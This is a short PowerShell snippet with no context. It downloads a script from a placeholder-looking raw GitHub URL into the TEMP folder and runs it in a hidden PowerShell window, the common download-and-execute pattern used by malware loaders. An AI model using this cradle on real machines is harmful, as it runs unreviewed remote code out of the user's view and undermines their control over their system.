$url = "https://raw.githubusercontent.com/example/project/main/run.ps1"
$scriptPath = "$env:TEMP\run.ps1"
Invoke-WebRequest -Uri $url -OutFile $scriptPath
Start-Process -FilePath powershell.exe -ArgumentList "-File $scriptPath" -WindowStyle Hidden
